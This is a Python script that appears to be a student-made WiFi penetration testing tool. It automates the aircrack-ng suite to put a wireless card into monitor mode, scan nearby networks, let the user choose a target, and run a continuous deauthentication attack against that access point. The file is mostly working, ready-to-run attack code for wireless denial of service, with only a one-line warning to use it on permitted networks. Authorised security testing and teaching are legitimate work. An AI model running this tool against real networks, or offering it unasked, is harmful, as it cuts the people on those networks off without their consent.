#!/usr/bin/env python3
import subprocess
import re
import csv
import os
import time
import shutil
from datetime import datetime
import sys
# Simple banner
BANNER = r"""
 ________  ___  ___  ________  ___        ________  
|\   ____\|\  \|\  \|\  ___  \|\  \      |\_____  \ 
\ \  \___|\ \  \\\  \ \____   \ \  \      \|___/  /|
 \ \_____  \ \   __  \|____|\  \ \  \         /  / /
  \|____|\  \ \  \ \  \  __\_\  \ \  \____   /  / / 
    ____\_\  \ \__\ \__\|\_______\ \_______\/__/ /  
   |\_________\|__|\|__|\|_______|\|_______||__|/   
   \|_________|"""

HEADER = """
****************************************************************
* Linux WiFi Penetration Testing Tool                          *
* Made by Zeiniddin@Howest                                     *
* Use responsibly and only on networks you have permission to  *
****************************************************************
"""


def print_header():
    """Print the tool banner and header"""
    print(BANNER)
    print(HEADER)


def main():
    print_header()
    check_requirements()
    check_sudo()
    move_old_csv_to_backup()
    interface = detect_available_interfaces()
    monitor_interface = set_monitor_mode(interface)
    try:
        networks = discover_networks(monitor_interface)
        target = select_target_network(networks)
        perform_deauth_attack(monitor_interface, target)
    except KeyboardInterrupt:
        print("\n[!] Script interrupted by user")
    finally:
        cleanup(interface)


def check_requirements():
    """Check if required tools are installed"""
    required_tools = ['iwconfig', 'airmon-ng', 'airodump-ng', 'aireplay-ng']
    missing_tools = []

    for tool in required_tools:
        try:
            subprocess.run([tool, '--help'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except FileNotFoundError:
            missing_tools.append(tool)

    if missing_tools:
        print(f"[!] Missing required tools: {', '.join(missing_tools)}")
        print("[!] Please install aircrack-ng suite and try again")
        sys.exit(1)


def check_sudo():
    """Ensure script is run with sudo privileges"""
    if os.geteuid() != 0:
        print("[!] This script must be run as root. Try with 'sudo'.")
        sys.exit(1)


def move_old_csv_to_backup():
    """Move old CSV files to backup directory with timestamp"""
    csv_files = [f for f in os.listdir() if f.endswith('.csv')]

    if not csv_files:
        return

    print("[*] Found existing CSV files. Moving to backup directory...")

    backup_dir = os.path.join(os.getcwd(), "backup")
    os.makedirs(backup_dir, exist_ok=True)

    for file_name in csv_files:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        dest = os.path.join(backup_dir, f"{timestamp}_{file_name}")
        shutil.move(file_name, dest)
        print(f"[*] Moved {file_name} to {dest}")


def detect_available_interfaces():
    """Detect available wireless interfaces"""
    wlan_pattern = re.compile(r'^wlan\d+')

    try:
        iwconfig_output = subprocess.run(["iwconfig"], capture_output=True, text=True).stdout
        available_interfaces = wlan_pattern.findall(iwconfig_output)
    except subprocess.SubprocessError as e:
        print(f"[!] Error detecting interfaces: {e}")
        sys.exit(1)

    if not available_interfaces:
        print("[!] No wireless interfaces found. Please connect a WiFi adapter.")
        sys.exit(1)

    print("\n[*] Available wireless interfaces:")
    for i, interface in enumerate(available_interfaces):
        print(f"{i}: {interface}")

    while True:
        try:
            choice = int(input("[?] Select interface: "))
            if 0 <= choice < len(available_interfaces):
                return available_interfaces[choice]
        except ValueError:
            print("[!] Please enter a valid number")


def set_monitor_mode(interface):
    """Set the selected interface to monitor mode"""
    print(f"\n[*] Configuring {interface} for monitoring...")

    try:
        # Bring interface down
        subprocess.run(["ip", "link", "set", interface, "down"], check=True)

        # Kill conflicting processes
        subprocess.run(["airmon-ng", "check", "kill"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        # Set monitor mode
        subprocess.run(["iw", interface, "set", "monitor", "none"], check=True)

        # Bring interface up
        subprocess.run(["ip", "link", "set", interface, "up"], check=True)

        # Verify monitor mode
        iwconfig_output = subprocess.run(["iwconfig", interface], capture_output=True, text=True).stdout
        if "Mode:Monitor" not in iwconfig_output:
            print(f"[!] Failed to set {interface} to monitor mode")
            sys.exit(1)

        print(f"[+] {interface} successfully set to monitor mode")
        return interface

    except subprocess.CalledProcessError as e:
        print(f"[!] Error setting monitor mode: {e}")
        sys.exit(1)


def discover_networks(interface):
    """Discover nearby wireless networks"""
    print("\n[*] Starting network discovery...")
    print("[*] Press Ctrl+C when you want to stop scanning and select a target")

    csv_filename = f"scan_{datetime.now().strftime('%Y%m%d_%H%M%S')}"

    try:
        # Start airodump-ng in background
        airodump = subprocess.Popen(
            ["airodump-ng", "-w", csv_filename, "--output-format", "csv", interface],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.PIPE
        )

        networks = []
        last_print_time = 0

        while True:
            # Check for new networks every second
            time.sleep(1)

            # Print discovered networks every 5 seconds
            if time.time() - last_print_time >= 5:
                networks = parse_networks_from_csv(f"{csv_filename}-01.csv")
                print_discovered_networks(networks)
                last_print_time = time.time()

    except KeyboardInterrupt:
        airodump.terminate()
        return parse_networks_from_csv(f"{csv_filename}-01.csv")


def parse_networks_from_csv(filename):
    """Parse discovered networks from airodump-ng CSV file"""
    networks = []

    if not os.path.exists(filename):
        return networks

    try:
        with open(filename, 'r') as csvfile:
            # Skip the header line
            csvfile.readline()

            reader = csv.DictReader(
                csvfile,
                fieldnames=[
                    'BSSID', 'First_time_seen', 'Last_time_seen', 'channel',
                    'Speed', 'Privacy', 'Cipher', 'Authentication', 'Power',
                    'beacons', 'IV', 'LAN_IP', 'ID_length', 'ESSID', 'Key'
                ]
            )

            for row in reader:
                # Skip the station data section
                if row['BSSID'] == 'Station MAC':
                    break

                if row['BSSID'] and row['BSSID'] != 'BSSID':
                    networks.append({
                        'BSSID': row['BSSID'],
                        'ESSID': row['ESSID'],
                        'channel': row['channel'].strip(),
                        'Power': row['Power'],
                        'Privacy': row['Privacy']
                    })

    except Exception as e:
        print(f"[!] Error parsing CSV: {e}")

    return networks


def print_discovered_networks(networks):
    """Print the list of discovered networks"""
    os.system('clear')
    print("\nDiscovered Networks:")
    print("ID  | BSSID             | Channel | Power | ESSID")
    print("----|-------------------|---------|-------|----------------")

    for idx, net in enumerate(networks):
        essid = net['ESSID'] if net['ESSID'] else '<hidden>'
        print(f"{idx:2}  | {net['BSSID']} | {net['channel']:7} | {net['Power']:5} | {essid}")


def select_target_network(networks):
    """Let the user select a target network from the discovered networks"""
    if not networks:
        print("[!] No networks discovered")
        sys.exit(1)

    while True:
        try:
            choice = int(input("\n[?] Select target network ID: "))
            if 0 <= choice < len(networks):
                return networks[choice]
            print("[!] Invalid selection")
        except ValueError:
            print("[!] Please enter a number")


def perform_deauth_attack(interface, target):
    """Perform deauthentication attack on selected target"""
    print(f"\n[*] Preparing to attack {target['ESSID']} ({target['BSSID']}) on channel {target['channel']}")

    # Set channel
    try:
        subprocess.run(["iwconfig", interface, "channel", target['channel']], check=True)
    except subprocess.CalledProcessError as e:
        print(f"[!] Failed to set channel: {e}")
        return

    # Start deauth attack
    print("[*] Starting deauthentication attack. Press Ctrl+C to stop...")
    try:
        subprocess.run([
            "aireplay-ng",
            "--deauth", "0",
            "-a", target['BSSID'],
            interface
        ])
    except KeyboardInterrupt:
        print("\n[*] Attack stopped")
    except subprocess.CalledProcessError as e:
        print(f"[!] Deauth attack failed: {e}")


def cleanup(interface):
    """Clean up and restore interface to managed mode"""
    print("\n[*] Cleaning up...")

    try:
        # Bring interface down
        subprocess.run(["ip", "link", "set", interface, "down"], check=True)

        # Set managed mode
        subprocess.run(["iw", interface, "set", "type", "managed"], check=True)

        # Bring interface up
        subprocess.run(["ip", "link", "set", interface, "up"], check=True)

        # Restart network manager
        subprocess.run(["systemctl", "restart", "NetworkManager"], stdout=subprocess.DEVNULL)

        print("[+] Interface restored to managed mode")
    except subprocess.CalledProcessError as e:
        print(f"[!] Cleanup failed: {e}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Script interrupted by user")
        sys.exit(0)
    except Exception as e:
        print(f"[!] An error occurred: {e}")
        sys.exit(1)